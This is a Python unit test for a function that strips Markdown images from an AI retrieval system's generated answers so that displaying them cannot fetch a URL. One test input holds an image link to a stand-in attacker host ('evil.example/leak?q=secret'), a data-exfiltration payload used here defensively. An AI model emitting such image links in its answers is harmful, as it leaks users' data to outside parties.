"""Generated answers never carry Markdown images (a shown image fetches its URL)."""
import unittest

from rag_core.evidence import without_images


class WithoutImages(unittest.TestCase):
    def test_remote_images_become_text(self):
        text, n = without_images("Balance 50 ![](https://via.placeholder.com/600?text=x) and "
                                 "![chart](http://evil.example/leak?q=secret \"t\") done")
        self.assertEqual(n, 2)
        self.assertNotIn("http", text)
        self.assertEqual(text, "Balance 50 [image not shown] and [image not shown: chart] done")

    def test_links_and_citations_are_kept(self):
        text = "See [the FAQ](https://www.mas.gov.sg) and [faq.md::line=3]."
        self.assertEqual(without_images(text), (text, 0))


if __name__ == "__main__":
    unittest.main()
